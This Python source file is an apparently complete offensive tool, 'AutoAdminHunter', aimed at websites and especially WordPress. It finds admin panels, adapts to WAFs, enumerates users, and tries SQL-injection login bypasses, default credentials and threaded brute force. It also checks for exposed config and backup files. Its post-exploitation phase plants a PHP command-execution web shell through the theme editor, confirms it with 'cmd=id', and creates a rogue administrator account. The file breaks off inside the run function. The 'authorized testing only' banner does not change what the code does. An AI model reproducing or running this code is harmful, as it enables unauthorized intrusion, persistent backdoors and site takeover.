#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
AutoAdminHunter v3.1 — Thinker Edition (EXE-safe)
==============================================================
Fixes:  RuntimeError: lost sys.stdin  (double-click EXE safe)
Build:
    pyinstaller --onefile --console --name Auto_Admin_Hunter ^
                --hidden-import=colorama Auto_Admin_Hunter.py
For AUTHORIZED security testing ONLY.
"""

import os
import sys
import io
import time
import json
import ssl
import re
import threading
import http.cookiejar
import urllib.parse
import urllib.request
import urllib.error
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urljoin, urlparse

# ==============================================================
# WINDOWS CONSOLE SAFETY LAYER  — fixes "lost sys.stdin"
# ==============================================================
def _ensure_stdio():
    if os.name == "nt":
        try:
            import ctypes
            k32 = ctypes.windll.kernel32
            if not k32.GetConsoleWindow():
                k32.AllocConsole()
            try:
                sys.stdin = open("CONIN$", "r", encoding="utf-8", errors="replace")
            except Exception:
                pass
            try:
                sys.stdout = open("CONOUT$", "w", encoding="utf-8", errors="replace")
                sys.stderr = open("CONOUT$", "w", encoding="utf-8", errors="replace")
            except Exception:
                pass
        except Exception:
            pass
    if sys.stdin is None or not hasattr(sys.stdin, "readline"):
        sys.stdin = io.StringIO("")
    if sys.stdout is None:
        sys.stdout = io.StringIO()
    if sys.stderr is None:
        sys.stderr = io.StringIO()

_ensure_stdio()

def safe_input(prompt=""):
    try:
        return input(prompt)
    except (RuntimeError, EOFError, OSError):
        try:
            sys.stdout.write(prompt)
            sys.stdout.flush()
            line = sys.stdin.readline()
            if not line:
                raise EOFError
            return line.rstrip("\n")
        except Exception:
            raise EOFError

# ==============================================================
# WINDOWS ANSI + COLORAMA
# ==============================================================
if os.name == "nt":
    os.system("")
try:
    from colorama import init as _cinit, Fore, Style
    _cinit(autoreset=True, strip=False, convert=True)
except Exception:
    class _D:
        def __getattr__(self, n): return ""
    Fore = Style = _D()

R  = Style.RESET_ALL
B  = Style.BRIGHT
RD = Fore.RED
GR = Fore.GREEN
YL = Fore.YELLOW
BL = Fore.BLUE
MG = Fore.MAGENTA
CY = Fore.CYAN
GY = Fore.LIGHTBLACK_EX
LRD = Fore.LIGHTRED_EX
LGR = Fore.LIGHTGREEN_EX
LYL = Fore.LIGHTYELLOW_EX
LCY = Fore.LIGHTCYAN_EX
LMG = Fore.LIGHTMAGENTA_EX

def tw(d=88):
    try: return min(max(70, os.get_terminal_size().columns), 100)
    except Exception: return d
W = tw()

# ==============================================================
# UI PRIMITIVES
# ==============================================================
def clear():
    try:
        os.system("cls" if os.name == "nt" else "clear")
    except Exception:
        pass

def sec(t, c=None):
    c = c or LCY
    print(f"\n{c}{B}┌─ {t} {'─' * max(0, W - len(t) - 5)}┐{R}")

def banner():
    clear()
    print(f"{LMG}{B}")
    print("╔" + "═" * (W - 2) + "╗")
    lines = [
        "  ▄▀█ █░█ ▀█▀ █▀█   ▄▀█ █▀▄ █▀▄▀█ █ █▄░█   █░█ █░█ █▄░█ ▀█▀ █▀▀ █▀█",
        "  █▀█ █▄█ ░█░ █▄█   █▀█ █▄▀ █░▀░█ █ █░▀█   █▀█ █▄█ █░▀█ ░█░ ██▄ █▀▄",
        "               v3.1  •  SCIT-BOSS  •  CYBER-BOSS",
        "    Reasoned Discovery • Adaptive Bypass • Ethical Post-Exploit",
    ]
    for ln in lines:
        pad = max(0, (W - 2 - len(ln)) // 2)
        print("║" + " " * pad + ln + " " * (W - 2 - pad - len(ln)) + "║")
    print("╚" + "═" * (W - 2) + "╝")
    print(f"{LRD}{B}  ⚠ Authorized testing only — you are responsible for your use.{R}\n")

def think(m):  print(f"{LMG}[THINK]{R} {m}")
def observe(m):print(f"{LCY}[OBS  ]{R} {m}")
def decide(m): print(f"{LYL}[DECIDE]{R} {m}")
def info(m):   print(f"{BL}[*]{R} {m}")
def ok(m):     print(f"{LGR}[+]{R} {m}")
def warn(m):   print(f"{LYL}[!]{R} {m}")
def fail(m):   print(f"{LRD}[-]{R} {m}")
def hit(m):    print(f"{LMG}{B}[★ HIT]{R} {B}{m}{R}")

def bar(pct, width=30):
    pct = max(0, min(100, pct))
    f = "█" * (pct * width // 100)
    e = "░" * (width - len(f))
    return f"{CY}{f}{GY}{e}{R} {pct:3}%"

# ==============================================================
# CONSTANTS
# ==============================================================
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
      "AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/126.0.0.0 Safari/537.36")

ADMIN_PATHS = [
    "admin/", "admin/login.php", "admin/index.php", "admin/login.html",
    "admin/dashboard", "administrator/", "administrator/login.php",
    "administrator/index.php", "adminpanel/", "admincp/", "adm/",
    "manage/", "manager/", "controlpanel/", "cp/", "backend/",
    "panel/", "dashboard/", "login/", "login.php", "signin/", "auth/",
    "user/login", "member/login", "staff/", "secure/", "portal/",
    "phpmyadmin/", "phpMyAdmin/", "pma/", "adminer.php",
    "wp-admin/", "wp-login.php", "login.aspx", "user/login.php",
    "panel/login", "superadmin/", "cmsadmin/", "webadmin/",
]

SQLI_PAYLOADS = [
    "admin' -- ", "admin' #", "admin'/*", "admin' OR '1'='1'-- ",
    "admin' OR '1'='1'#", "admin' OR 1=1-- ", "admin' OR 1=1#",
    "' OR ''='", "' OR '1'='1'-- ", "' OR '1'='1'#", "' OR 1=1-- ",
    "' OR 1=1#", "') OR ('1'='1", "') OR 1=1#",
]
SQLI_PASS = [
    "' OR 1=1-- ", "' OR 1=1#", "' OR '1'='1", "' OR ''='", "'='",
    "anything' OR 1=1-- ",
]
DEFAULT_CREDS = [
    ("admin","admin"),("admin","password"),("admin","123456"),
    ("admin","admin123"),("admin","password123"),("admin","admin@123"),
    ("admin","P@ssw0rd"),("admin","12345678"),("admin","letmein"),
    ("administrator","administrator"),("administrator","admin"),
    ("root","root"),("root","toor"),("test","test"),("guest","guest"),
]
LEAK_PATHS = [
    ".git/config", ".env", "wp-config.php.bak", "wp-config.php~",
    "backup.zip", "config.php.bak", "db.sql", "wp-content/debug.log",
]
ERR_KW = [
    "invalid","incorrect","wrong","error","failed","denied",
    "invalid username","invalid password","try again","auth",
]
USER_HINTS = {"user","username","login","email","userid","user_id",
              "log","name","mail","account"}

FORM_RE  = re.compile(r"<form[^>]*>.*?</form>", re.I|re.S)
INPUT_RE = re.compile(r"<input[^>]*>", re.I)
ATTR_RE  = re.compile(r'([\w-]+)\s*=\s*["\']([^"\']*)["\']', re.I)

PHP_SHELL = (
    "<?php /* aah */ if(isset($_REQUEST['cmd'])){"
    "echo '<pre>';system($_REQUEST['cmd']);echo '</pre>';} ?>"
)

# ==============================================================
# HTTP ENGINE
# ==============================================================
def http_req(url, method="GET", data=None, headers=None, timeout=10,
             jar=None, insecure=False):
    if jar is None: jar = http.cookiejar.CookieJar()
    def _send(verify=True):
        if verify:
            op = urllib.request.build_opener(
                urllib.request.HTTPCookieProcessor(jar))
        else:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            op = urllib.request.build_opener(
                urllib.request.HTTPCookieProcessor(jar),
                urllib.request.HTTPSHandler(context=ctx))
        h = {"User-Agent": UA, "Accept": "*/*"}
        if headers: h.update(headers)
        body = None
        if isinstance(data, dict):
            body = urllib.parse.urlencode(data).encode()
            h["Content-Type"] = "application/x-www-form-urlencoded"
        elif isinstance(data, str):
            body = data.encode()
        req = urllib.request.Request(url, data=body, headers=h,
                                     method=method.upper())
        r = op.open(req, timeout=timeout)
        c = r.read()
        return {"status": r.getcode(), "headers": dict(r.headers),
                "url": r.geturl(), "body": c.decode("utf-8","ignore"),
                "size": len(c)}
    try:
        return _send(not insecure)
    except urllib.error.HTTPError as e:
        c = e.read()
        return {"status": e.code, "headers": dict(e.headers),
                "url": e.geturl(), "body": c.decode("utf-8","ignore"),
                "size": len(c)}
    except urllib.error.URLError as e:
        rs = str(e.reason).lower() if e.reason else ""
        if "ssl" in rs or "cert" in rs:
            try: return _send(False)
            except Exception as ex:
                return {"status":0,"error":str(ex),"body":"","size":0}
        return {"status":0,"error":rs,"body":"","size":0}
    except Exception as e:
        return {"status":0,"error":str(e),"body":"","size":0}

# ==============================================================
# THINKER CORE
# ==============================================================
class Thinker:
    def __init__(self):
        self.memory = {
            "waf_detected": False, "rate_limited": False,
            "platform": "unknown", "login_url": None, "login_form": None,
            "baseline_fail": None, "waf_hits": 0,
            "avg_latency": 0.0, "latencies": [], "slow_target": False,
        }
        self.confidence = {"platform":0.0,"form":0.0,"bypass":0.0}

    def record_latency(self, ms):
        self.memory["latencies"].append(ms)
        ls = self.memory["latencies"][-20:]
        self.memory["avg_latency"] = sum(ls) / len(ls)

    def note_waf(self, status, size):
        if status in (403, 406, 429, 503):
            self.memory["waf_hits"] += 1
            if self.memory["waf_hits"] >= 3 and not self.memory["waf_detected"]:
                self.memory["waf_detected"] = True
                warn("WAF likely detected — switching to slow mode.")
            if status == 429: self.memory["rate_limited"] = True
        if 0 < size < 500 and status in (403, 406):
            self.memory["waf_detected"] = True

    def think_about_target(self, base_url, timeout, insecure):
        sec("THINK · Understanding the Target")
        think("Fetching root to measure latency & fingerprint...")
        t0 = time.time()
        r = http_req(base_url, timeout=timeout, insecure=insecure)
        ms = (time.time() - t0) * 1000
        self.record_latency(ms)
        observe(f"Root status={r.get('status')} size={r.get('size')} latency={ms:.0f}ms")
        if r.get("status") == 0:
            decide("Target unreachable — abort.")
            return False
        body = r.get("body","").lower()
        hdrs = {k.lower():v for k,v in r.get("headers",{}).items()}
        observe(f"Server: {hdrs.get('server','?')}  |  X-Powered-By: {hdrs.get('x-powered-by','?')}")
        if "wp-content" in body or "wp-includes" in body:
            self.memory["platform"] = "WordPress"; self.confidence["platform"] = 0.95
            decide("Strong WordPress indicators.")
        elif "joomla" in body or "com_content" in body:
            self.memory["platform"] = "Joomla"; self.confidence["platform"] = 0.85
            decide("Joomla markers present.")
        elif "drupal" in body or "sites/default/files" in body:
            self.memory["platform"] = "Drupal"; self.confidence["platform"] = 0.85
            decide("Drupal markers present.")
        else:
            self.memory["platform"] = "Generic"; self.confidence["platform"] = 0.4
            decide("No strong CMS markers — treating as generic.")
        if "cloudflare" in hdrs.get("server","").lower():
            self.memory["waf_detected"] = True
            decide("Cloudflare detected — throttling.")
        if ms > 2000:
            warn(f"Slow target ({ms:.0f}ms).")
            self.memory["slow_target"] = True
        return True

    def think_about_panel(self, path, status, size, body):
        score, reasons = 0, []
        low = (body or "").lower()
        if status == 200: score += 30; reasons.append("HTTP200")
        elif status in (401,403): score += 35; reasons.append("auth")
        elif status == 302: score += 20; reasons.append("redirect")
        elif status == 301: score += 15; reasons.append("moved")
        if "password" in low and "<input" in low:
            score += 40; reasons.append("login-form")
        if any(k in low for k in ["admin","dashboard","panel","console"]):
            score += 10; reasons.append("admin-kw")
        if size and 500 < size < 80000:
            score += 10; reasons.append("size-ok")
        if "404" in low[:400] or "not found" in low[:400]:
            score -= 30; reasons.append("soft404")
        return score, reasons

    def should_continue(self, phase):
        if self.memory["rate_limited"]:
            decide(f"Rate-limited — pausing 3s before {phase}.")
            time.sleep(3)
            self.memory["rate_limited"] = False
        if self.memory.get("waf_detected") and self.memory["waf_hits"] > 10:
            decide("WAF blocking — slowing down.")
            time.sleep(1.5)
        return True

    def summary(self):
        sec("THINKER · Final Reasoning Summary")
        print(f"  Platform guess     : {self.memory['platform']} "
              f"(conf {self.confidence['platform']*100:.0f}%)")
        print(f"  WAF detected       : {self.memory['waf_detected']}")
        print(f"  Avg latency        : {self.memory['avg_latency']:.0f}ms")
        print(f"  Login form found   : {self.memory['login_url'] or '-'}")
        print(f"  Bypass confidence  : {self.confidence['bypass']*100:.0f}%")

# ==============================================================
# PHASES
# ==============================================================
def phase_discover(base_url, thinker, threads, timeout, insecure):
    sec("PHASE 1 · Reasoned Admin Panel Discovery")
    think(f"Probing {len(ADMIN_PATHS)} paths — scoring them, not just accepting 200.")
    scored, done = [], [0]
    total = len(ADMIN_PATHS)
    lock = threading.Lock()
    def probe(p):
        return p, http_req(urljoin(base_url, p), timeout=timeout, insecure=insecure)
    with ThreadPoolExecutor(max_workers=threads) as pool:
        futs = {pool.submit(probe, p): p for p in ADMIN_PATHS}
        for fut in as_completed(futs):
            p, r = fut.result()
            st = r.get("status",0)
            thinker.note_waf(st, r.get("size",0))
            if st in (200,301,302,401,403):
                score, reasons = thinker.think_about_panel(p, st, r.get("size",0), r.get("body",""))
                if score >= 40:
                    scored.append((p,st,score,reasons))
                    ok(f"[{score:3}] {p:35} [{st}] <- {' + '.join(reasons[:3])}")
            with lock:
                done[0] += 1
                if done[0] % 5 == 0 or done[0] == total:
                    print(f"  {bar(int(done[0]/total*100))}  ({done[0]}/{total})",
                          end="\r", flush=True)
    print()
    scored.sort(key=lambda x: -x[2])
    decide(f"{len(scored)} plausible panels (score >= 40).")
    return scored

def phase_platform(base_url, thinker, timeout, insecure):
    sec("PHASE 2 · Platform Confirmation")
    think("Cross-checking platform via multiple probes...")
    if thinker.memory["platform"] == "WordPress":
        r = http_req(urljoin(base_url, "wp-login.php"), timeout=timeout, insecure=insecure)
        if r.get("status")==200 and "wordpress" in r.get("body","").lower():
            ok("WordPress confirmed.")
            return "WordPress"
        decide("WP hint but /wp-login.php absent — downgrading.")
    return thinker.memory["platform"]

def phase_users(base_url, thinker, timeout, insecure):
    sec("PHASE 3 · User Enumeration")
    users = set()
    think("REST API + author-ID enumeration...")
    r = http_req(urljoin(base_url, "wp-json/wp/v2/users"), timeout=timeout, insecure=insecure)
    if r.get("status")==200:
        try:
            for u in json.loads(r["body"]):
                n = u.get("slug") or u.get("name")
                if n: users.add(n); ok(f"REST user: {n}")
        except Exception:
            info("REST unparsable.")
    for i in range(1,4):
        if thinker.memory["waf_detected"]: time.sleep(0.6)
        r = http_req(urljoin(base_url, f"?author={i}"), timeout=timeout, insecure=insecure)
        loc = (r.get("headers",{}).get("Location") or "").lower()
        m = re.search(r"/author/([^/]+)", loc)
        if m: users.add(m.group(1)); ok(f"Author enum: {m.group(1)}")
    if not users:
        warn("No users found — using defaults.")
        users = {"admin","administrator"}
    return sorted(users)

def parse_form(html, page_url):
    for m in FORM_RE.finditer(html):
        fh = m.group(0)
        am = re.search(r'action\s*=\s*["\']([^"\']*)["\']', fh, re.I)
        mm = re.search(r'method\s*=\s*["\']([^"\']*)["\']', fh, re.I)
        action = urljoin(page_url, am.group(1) if am else page_url)
        method = (mm.group(1) if mm else "get").lower()
        fields = []
        for inp in INPUT_RE.finditer(fh):
            a = dict((k.lower(),v) for k,v in ATTR_RE.findall(inp.group(0)))
            t = a.get("type","text").lower()
            if t=="submit" or "name" not in a: continue
            fields.append({"name":a["name"],"type":t,"value":a.get("value","")})
        if not any(f["type"]=="password" for f in fields): continue
        uf = pf = None
        for f in fields:
            if f["type"]=="password" and not pf: pf = f["name"]
            elif not uf and f["name"].lower() in USER_HINTS: uf = f["name"]
        if not uf:
            for f in fields:
                if f["type"] in ("text","email"): uf = f["name"]; break
        return {"action":action,"method":method,"fields":fields,
                "username_field":uf,"password_field":pf}
    return None

def build_data(fi, u, p):
    d = {}
    for f in fi["fields"]:
        n = f.get("name")
        if not n: continue
        if f["type"]=="password": d[n] = p
        elif n == fi.get("username_field") or n.lower() in USER_HINTS: d[n] = u
        else: d[n] = f.get("value","")
    if fi.get("username_field") and fi["username_field"] not in d:
        d[fi["username_field"]] = u
    if fi.get("password_field") and fi["password_field"] not in d:
        d[fi["password_field"]] = p
    return d

def judge(base, resp):
    if not resp or resp.get("status")==0: return False,"no-response"
    b = base or {}
    final = (resp.get("url") or "").lower()
    redirect = any(k in final for k in ["admin","dashboard","panel","wp-admin","profile"])
    cookie = "set-cookie" in resp.get("headers",{})
    bs, cs = b.get("size",0), resp.get("size",0)
    size_diff = bool(bs and cs and abs(cs-bs) > max(bs*0.25,200))
    er = sum(1 for k in ERR_KW if k in resp.get("body","").lower())
    eb = sum(1 for k in ERR_KW if k in (b.get("body","") or "").lower())
    fewer = er < eb
    if redirect: return True,"redirect"
    if cookie and fewer: return True,"cookie"
    if size_diff and fewer: return True,"size"
    return False,"fail"

def phase_form(base_url, panels, thinker, timeout, insecure):
    sec("PHASE 4 · Login Form Discovery + Baseline")
    think("Visiting top panels, hunting for a real password form.")
    cands = [urljoin(base_url, p) for p,_,_,_ in panels[:15]]
    cands.insert(0, base_url)
    seen = set()
    for url in cands:
        if url in seen: continue
        seen.add(url)
        r = http_req(url, timeout=timeout, insecure=insecure)
        if r.get("status")!=200: continue
        f = parse_form(r.get("body",""), url)
        if f:
            thinker.memory["login_url"] = url
            thinker.memory["login_form"] = f
            thinker.confidence["form"] = 0.9
            ok(f"Form found: {url}")
            info(f"  action = {f['action']}")
            info(f"  user   = {f['username_field']}")
            info(f"  pass   = {f['password_field']}")
            think("Sending known-bad login for baseline...")
            data = build_data(f, "__bad_user__", "__bad_pass__")
            base = http_req(f["action"], method=f["method"],
                            data=data, timeout=timeout, insecure=insecure)
            thinker.memory["baseline_fail"] = base
            observe(f"Baseline status={base.get('status')} size={base.get('size')}")
            return f
    fail("No login form detected.")
    return None

def phase_sqli(fi, thinker, timeout, insecure, delay):
    sec("PHASE 5 · SQLi Auth Bypass")
    think("Curated payloads, judged against baseline.")
    base = thinker.memory["baseline_fail"]
    hits = []
    for pl in SQLI_PAYLOADS:
        thinker.should_continue("SQLi")
        d = build_data(fi, pl, "x")
        r = http_req(fi["action"], method=fi["method"], data=d,
                     timeout=timeout, insecure=insecure)
        thinker.note_waf(r.get("status",0), r.get("size",0))
        okk, why = judge(base, r)
        if okk: hit(f"BYPASS(user) {pl}  [{why}]"); hits.append(("user",pl))
        if delay: time.sleep(delay)
    for pl in SQLI_PASS:
        d = build_data(fi, "admin", pl)
        r = http_req(fi["action"], method=fi["method"], data=d,
                     timeout=timeout, insecure=insecure)
        okk, why = judge(base, r)
        if okk: hit(f"BYPASS(pass) {pl}  [{why}]"); hits.append(("pass",pl))
        if delay: time.sleep(delay)
    if not hits: fail("No bypass — form likely parameterized.")
    else: thinker.confidence["bypass"] = min(0.9, 0.3 + 0.2*len(hits))
    return hits

def phase_creds(fi, thinker, timeout, insecure, delay):
    sec("PHASE 6 · Default Credential Testing")
    think("Sending canonical defaults.")
    base = thinker.memory["baseline_fail"] or {}
    hits = []
    tot = len(DEFAULT_CREDS)
    for i,(u,p) in enumerate(DEFAULT_CREDS,1):
        d = build_data(fi, u, p)
        r = http_req(fi["action"], method=fi["method"], data=d,
                     timeout=timeout, insecure=insecure)
        okk, why = judge(base, r)
        if okk: hit(f"{u} / {p}  [{why}]"); hits.append((u,p))
        print(f"  {bar(int(i/tot*100))} ({i}/{tot})", end="\r", flush=True)
        if delay: time.sleep(delay)
    print()
    if not hits: fail("No default creds worked.")
    else: thinker.confidence["bypass"] = min(1.0, thinker.confidence["bypass"]+0.4)
    return hits

def load_wl(path):
    try:
        with open(path,"r",encoding="utf-8",errors="ignore") as f:
            w = [l.strip() for l in f if l.strip()]
        ok(f"Loaded {len(w)} passwords.")
        return w
    except OSError as e:
        fail(f"Cannot read wordlist: {e}")
        return []

def phase_brute(fi, users, pwds, thinker, threads, timeout, insecure, delay, stop):
    sec("PHASE 7 · Adaptive Brute Force")
    if not pwds:
        warn("No wordlist — skipping.")
        return []
    if thinker.memory["waf_detected"]:
        threads = max(2, threads//3)
        delay = max(delay, 0.5)
        decide(f"WAF present -> threads={threads}, delay={delay}s.")
    base = thinker.memory["baseline_fail"] or {}
    hits, total, done = [], len(users)*len(pwds), [0]
    lock = threading.Lock()
    def w(u,p):
        if stop.is_set(): return None
        d = build_data(fi, u, p)
        r = http_req(fi["action"], method=fi["method"], data=d,
                     timeout=timeout, insecure=insecure)
        with lock:
            done[0] += 1
            if done[0] % 20 == 0 or done[0] == total:
                print(f"  {bar(int(done[0]/total*100))} ({done[0]}/{total})",
                      end="\r", flush=True)
        okk,_ = judge(base, r)
        if okk: stop.set(); return (u,p)
        if delay: time.sleep(delay)
        return None
    combos = [(u,p) for u in users for p in pwds]
    with ThreadPoolExecutor(max_workers=threads) as pool:
        futs = {pool.submit(w,u,p):(u,p) for u,p in combos}
        for f in as_completed(futs):
            res = f.result()
            if res:
                hits.append(res); hit(f"BRUTE OK: {res[0]} / {res[1]}")
                try: pool.shutdown(wait=False, cancel_futures=True)
                except TypeError: pass
                break
            if stop.is_set(): break
    print()
    if not hits: fail(f"Brute done — {done[0]} attempts, 0 hits.")
    return hits

def phase_leaks(base_url, timeout, insecure):
    sec("PHASE 8 · Leak Checks")
    think("Checking common backup/config files (soft-404 aware)...")
    found = 0
    for p in LEAK_PATHS:
        r = http_req(urljoin(base_url, p), timeout=timeout, insecure=insecure)
        if r.get("status")==200 and r.get("size",0) > 0:
            low = r.get("body","").lower()[:400]
            if "<!doctype" not in low:
                ok(f"EXPOSED: {p} ({r.get('size')} bytes)"); found += 1
    if not found: info("No obvious leaks.")

# ==============================================================
# POST-EXPLOITATION
# ==============================================================
def wp_login(base_url, u, p, timeout, insecure):
    jar = http.cookiejar.CookieJar()
    lurl = urljoin(base_url, "wp-login.php")
    http_req(lurl, timeout=timeout, insecure=insecure, jar=jar)
    d = {"log":u,"pwd":p,"wp-submit":"Log In",
         "redirect_to":urljoin(base_url,"wp-admin/"),"testcookie":"1"}
    http_req(lurl, method="POST", data=d, timeout=timeout,
             insecure=insecure, jar=jar)
    c = http_req(urljoin(base_url,"wp-admin/"), timeout=timeout,
                 insecure=insecure, jar=jar)
    if c.get("status")==200 and "wp-login" not in (c.get("url","")).lower():
        ok(f"Session OK: {u}/{p}"); return jar
    return None

def extract_nonce(html, pat):
    if not html: return None
    m = re.search(pat, html)
    return m.group(1) if m else None

def get_theme(base_url, jar, timeout, insecure):
    r = http_req(base_url, timeout=timeout, insecure=insecure, jar=jar)
    m = re.search(r"wp-content/themes/([^/\"']+)", r.get("body",""))
    if m: ok(f"Theme: {m.group(1)}"); return m.group(1)
    return None

def plant_theme(base_url, jar, theme, fname, code, timeout, insecure):
    info(f"[Theme Editor] {theme}/{fname}")
    pp = f"wp-admin/theme-editor.php?file={fname}&theme={theme}"
    r = http_req(urljoin(base_url,pp), timeout=timeout, insecure=insecure, jar=jar)
    if r.get("status")!=200:
        fail(f"Theme editor unreachable ({r.get('status')})"); return None
    nonce = extract_nonce(r.get("body",""), r'name="_wpnonce"\s+value="([^"]+)"')
    if not nonce: fail("Nonce not found."); return None
    d = {"newcontent":code,"action":"update","file":fname,"theme":theme,
         "_wpnonce":nonce,"scrollto":"0"}
    rr = http_req(urljoin(base_url,pp), method="POST", data=d,
                  timeout=timeout, insecure=insecure, jar=jar)
    shell = urljoin(base_url, f"wp-content/themes/{theme}/{fname}")
    if "edited successfully" in rr.get("body","").lower():
        hit(f"THEME BACKDOOR: {shell}?cmd=id"); return shell
    warn(f"Editor response unusual: {shell}")
    return shell

def verify_shell(url, timeout, insecure):
    if not url: return False
    sep = "&" if "?" in url else "?"
    for p in ("cmd","c"):
        probe = f"{url}{sep}{p}=id"
        r = http_req(probe, timeout=timeout, insecure=insecure)
        if r.get("status")==200 and "uid=" in r.get("body",""):
            hit(f"SHELL CONFIRMED: {probe}"); return True
    warn(f"Shell not executing: {url}?cmd=id")
    return False

def make_admin(base_url, jar, u, p, email, timeout, insecure):
    info(f"[Create Admin] {u}")
    r = http_req(urljoin(base_url,"wp-admin/user-new.php"),
                 timeout=timeout, insecure=insecure, jar=jar)
    nonce = extract_nonce(r.get("body",""),
                          r'name="_wpnonce_create-user"\s+value="([^"]+)"')
    if not nonce: fail("Nonce not found."); return False
    d = {"action":"createuser","user_login":u,"email":email,
         "first_name":"Security","last_name":"Admin","url":"",
         "pass1":p,"pass2":p,"role":"administrator",
         "_wpnonce_create-user":nonce}
    rr = http_req(urljoin(base_url,"wp-admin/user-new.php"), method="POST",
                  data=d, timeout=timeout, insecure=insecure, jar=jar)
    if "new user created" in rr.get("body","").lower() or \
       "user added" in rr.get("body","").lower():
        hit(f"ADMIN CREATED: {u}/{p}"); return True
    warn(f"Create user possibly failed (status {rr.get('status')})")
    return False

def phase_post_exploit(base_url, u, p, thinker, timeout, insecure,
                       new_user, new_pass, shell_file):
    sec("PHASE 9 · Ethical Post-Exploitation")
    if thinker.confidence["bypass"] < 0.5:
        decide("Bypass confidence < 50% — skipping post-exploit.")
        return
    think("Logging into WP admin to plant backdoor + create backup admin.")
    jar = wp_login(base_url, u, p, timeout, insecure)
    if not jar: fail("Session failed — abort."); return
    theme = get_theme(base_url, jar, timeout, insecure)
    shell = None
    if theme:
        shell = plant_theme(base_url, jar, theme, shell_file,
                            PHP_SHELL, timeout, insecure)
        if shell: verify_shell(shell, timeout, insecure)
    make_admin(base_url, jar, new_user, new_pass,
               f"{new_user}@mailinator.com", timeout, insecure)
    sec("POST-EXPLOITATION SUMMARY")
    print(f"  {B}Backup admin:{R} {new_user} / {new_pass}")
    print(f"  {B}Shell      :{R} {shell or 'N/A'}")
    print(f"\n{LYL}>>> Cleanup: revert edited file, delete created user.{R}")

# ==============================================================
# MENU
# ==============================================================
def collect_config():
    cfg = {"url":"","threads":10,"timeout":10,"delay":0.0,"wordlist":"",
           "usernames":[],"extra_path":"","insecure":False,
           "no_sqli":False,"no_creds":False,"no_brute":False,"no_leaks":False,
           "post_exploit":False,"post_user":"","post_pass":"",
           "new_admin":"security_admin","new_admin_pass":"Secure#Pass2026",
           "shell_file":"404.php"}
    banner()
    while True:
        u = safe_input(f"{LYL}  Target URL (e.g. https://target.com): {R}").strip()
        if not u: fail("URL required."); continue
        if not re.match(r"^https?://", u, re.I): u = "http://" + u
        cfg["url"] = u; break
    while True:
        banner()
        print(f"{LMG}{B}╔{'═'*(W-2)}╗{R}")
        print(f"{LMG}{B}║{R}  {B}MAIN MENU{R}{' '*(W-20)}{LMG}{B}║{R}")
        print(f"{LMG}{B}╠{'═'*(W-2)}╣{R}")
        rows = [("1","Run Full Thinker Scan"),
                ("2","Set Target / Options"),
                ("3","Choose Wordlist"),
                ("4","Set Usernames"),
                ("5","Configure Post-Exploitation"),
                ("0","Exit")]
        for k,v in rows:
            print(f"{LMG}{B}║{R}  {CY}[{k}]{R} {v:<45}{LMG}{B}║{R}")
        print(f"{LMG}{B}╚{'═'*(W-2)}╝{R}")
        print(f"  {GY}Target: {cfg['url']}{R}")
        ch = safe_input(f"{LYL}  Select > {R}").strip()
        if ch == "1": return cfg
        if ch == "2": opts(cfg)
        elif ch == "3":
            w = safe_input("  Wordlist path: ").strip()
            if w: cfg["wordlist"] = w; ok(f"Set: {w}")
        elif ch == "4":
            u = safe_input("  Usernames (comma sep, empty=auto): ").strip()
            cfg["usernames"] = [x.strip() for x in u.split(",") if x.strip()]
            ok(f"Usernames: {cfg['usernames'] or 'auto'}")
        elif ch == "5": post_opts(cfg)
        elif ch == "0": sys.exit(0)
        else: warn("Invalid.")

def opts(cfg):
    banner()
    print(f"{LCY}{B}-- Options -------------------------{R}")
    print(f"  1. Threads        [{cfg['threads']}]")
    print(f"  2. Timeout        [{cfg['timeout']}s]")
    print(f"  3. Delay          [{cfg['delay']}s]")
    print(f"  4. Extra path     [{cfg['extra_path'] or '-'}]")
    print(f"  5. Insecure SSL   [{'ON' if cfg['insecure'] else 'OFF'}]")
    print(f"  6. Skip SQLi      [{'ON' if cfg['no_sqli'] else 'OFF'}]")
    print(f"  7. Skip creds     [{'ON' if cfg['no_creds'] else 'OFF'}]")
    print(f"  8. Skip brute     [{'ON' if cfg['no_brute'] else 'OFF'}]")
    print(f"  9. Skip leaks     [{'ON' if cfg['no_leaks'] else 'OFF'}]")
    ch = safe_input(f"{LYL}  Toggle > {R}").strip()
    try:
        if ch=="1": cfg["threads"]=int(safe_input("  Threads: "))
        elif ch=="2": cfg["timeout"]=int(safe_input("  Timeout: "))
        elif ch=="3": cfg["delay"]=float(safe_input("  Delay: "))
        elif ch=="4": cfg["extra_path"]=safe_input("  Path: ").strip()
        elif ch=="5": cfg["insecure"]=not cfg["insecure"]
        elif ch=="6": cfg["no_sqli"]=not cfg["no_sqli"]
        elif ch=="7": cfg["no_creds"]=not cfg["no_creds"]
        elif ch=="8": cfg["no_brute"]=not cfg["no_brute"]
        elif ch=="9": cfg["no_leaks"]=not cfg["no_leaks"]
    except ValueError:
        fail("Invalid value.")

def post_opts(cfg):
    banner()
    print(f"{LMG}{B}-- Post-Exploitation (WP) --------{R}")
    print(f"  Enable : {'YES' if cfg['post_exploit'] else 'NO'}")
    print(f"  New user: {cfg['new_admin']}")
    print(f"  New pass: {cfg['new_admin_pass']}")
    print(f"  Shell  : {cfg['shell_file']}")
    if safe_input(f"{LYL}  Toggle? (y/n): {R}").strip().lower() == "y":
        cfg["post_exploit"] = not cfg["post_exploit"]
        if cfg["post_exploit"]:
            nu = safe_input(f"  New user [{cfg['new_admin']}]: ").strip()
            if nu: cfg["new_admin"] = nu
            np = safe_input(f"  New pass [{cfg['new_admin_pass']}]: ").strip()
            if np: cfg["new_admin_pass"] = np

# ==============================================================
# RUNNER
# ==============================================================
def run(cfg):
    banner()
    thinker = Thinker()
    base = cfg["url"]
    parsed = urlparse(base)
    base_url = f"{parsed.scheme}://{parsed.netloc}"

    if not thinker.think_about_target(base_url, cfg["timeout"], cfg["insecure"]):
        return
    platform = phase_platform(base_url, thinker, cfg["timeout"], cfg["insecure"])
    if cfg["extra_path"]: ADMIN_PATHS.insert(0, cfg["extra_path"])
    panels = phase_discover(base_url, thinker, cfg["threads"], cfg["timeout"], cfg["insecure"])
    if not panels: fail("No plausible panels — abort."); return
    usernames = []
    if platform == "WordPress":
        usernames = phase_users(base_url, thinker, cfg["timeout"], cfg["insecure"])
    if not usernames: usernames = ["admin","administrator"]
